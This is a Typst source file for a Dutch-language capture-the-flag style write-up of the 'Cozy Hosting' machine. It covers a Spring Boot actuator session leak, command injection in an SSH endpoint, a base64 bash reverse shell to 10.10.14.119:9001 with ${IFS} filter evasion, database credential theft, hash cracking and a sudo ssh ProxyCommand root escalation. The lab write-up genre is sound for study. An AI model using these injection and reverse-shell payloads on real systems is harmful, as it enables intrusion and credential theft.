#import "/template.typ": article

#document(
  "/writeups/cozy-hosting.html",
  title: "Browsed",
  date: datetime(year: 2023, month: 9, day: 22),
  keywords: ("linux", "easy"),
)[
  #show: article

  Het lijkt er op dat hier een webapplicatie draait met `Java`/`spring boot`.
  `/actuator` Is een standaard endpoint spring-boot applicaties waar informatie
  gelekt kan worden en als ik hier naar kijk zie ik dat deze vrij open staat.

  Met `/actuator/sessions` zijn de open sessies te zien inclusief de volgende
  sessie voor `kanderson`:

  ```
  {
     "87AE040E4612F5D43A3C6076019903AD" : "kanderson"
  }
  ```

  Deze sessie hijacken en hiermee is de admin pagina te bereiken. Op deze pagina
  is ook een `/executessh` endpoint en met testen lijkt hier de username vatbaar
  te zijn voor command injectie

  ```http
  POST /executessh HTTP/1.1
  Content-Type: application/x-www-form-urlencoded

  host=""&username=""
  ```

  Geeft:

  ```
  http://cozyhosting.htb/admin?error=
  usage: ssh [-46AaCfGgKkMNnqsTtVvXxYy] [-B bind_interface]           
  [-b bind_address] [-c cipher_spec] [-D [bind_address:]port]           
  [-E log_file] [-e escape_char] [-F configfile] [-I pkcs11]           
  [-i identity_file] [-J [user@]host[:port]] [-L address]           
  [-l login_name] [-m mac_spec] [-O ctl_cmd] [-o option] [-p port]           
  [-Q query_option] [-R address] [-S ctl_path] [-W host:port]           
  [-w local_tun[:remote_tun]] destination [command [argument ...]]/bin/bash: line 1: ${IFS}/dev/tcp/10.10.14.119/9001${IFS}0: ambiguous redirect
  ```

  = Payload

  Een relatief simpele base64 payload gemaakt en deze gebruikt voor de username
  om een reverse shell te krijgen:

  ```bash
  echo 'bash -i >& /dev/tcp/10.10.14.119/9001 0>&1' | base64 -w 0;
  # YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4xMC4xNC4xMTkvOTAwMSAwPiYxCg==

  # Payload
  echo "YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4xMC4xNC4xMTkvOTAwMSAwPiYxCg==" | base64 -d | bash

  # Sanitizing for upload with ${IFS} to replace spaces
  # ;echo${IFS%??}"YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4xMC4xNC4xMTkvOTAwMSAwPiYxCg=="${IFS%??}|${IFS%??}base64${IFS%??}-d${IFS%??}|${IFS%??}bash;
  ```

  = Foothold

  Met de reverse-shell heb ik niet echt veel. Geen home folder, geen
  interessante groepen, geen sudo rechten. Wel is te zien dat er een postgres
  instantie draait en met spring-boot weet ik dat er een
  `application.properties` gebruikt wordt voor configuratie. Hiervoor de `.jar`
  van de service gedownload en uitgepakt en bingo:

  ```
  spring.datasource.url=jdbc:postgresql://localhost:5432/cozyhosting
  spring.datasource.username=postgres
  spring.datasource.password=Vg&nvzAQ7XxR
  ```

  == Postgres

  Inloggen met de credentials op de database en de volgende tabellen zijn
  zichtbaar.

  ```
  cozyhosting-# \d

                List of relations
   Schema |     Name     |   Type   |  Owner
  --------+--------------+----------+----------
   public | hosts        | table    | postgres
   public | hosts_id_seq | sequence | postgres
   public | users        | table    | postgres
  ```

  En alle data uit de `users` tabel

  ```
     name    |                           password                           | role
  -----------+--------------------------------------------------------------+-------
   kanderson | $2a$10$E/Vcd9ecflmPudWeLSEIv.cvK6QjxjWlWXpij1NVNV3Mm6eH58zim | User
   admin     | $2a$10$SpKYdHLB0FOaT7n3x72wtuS0yR8uqqbNNpIPjUb2MZib3H9kVO8dm | Admin
  ```

  == Password cracking

  Met hashcat en de rockyou lijst vind ik hier het wachtwoord voor de admin
  hash, `manchesterunited`. Wanneer ik dit wachtwoord probeer voor alle
  gebruikers in `/etc/passwd` die een login shell hebben vind ik SSH toegang
  voor de `josh` user.

  = Privilege escalation

  `sudo -l` Als josh toont het volgende:

  ```
  josh@cozyhosting:~$ sudo -l
  Matching Defaults entries for josh on localhost:
      env_reset, mail_badpass,
      secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin, use_pty

  User josh may run the following commands on localhost:
      (root) /usr/bin/ssh *
  ```

  Op #link("https://gtfobins.org/gtfobins/ssh/")[GTFOBins] is te zien dat
  hiermee ook commands uitgevoerd kunnen worden en met het volgende heb ik een
  rootshell te pakken:

  ```bash
  sudo ssh -o ProxyCommand=';sh 0<&2 1>&2' -x
  ```
]
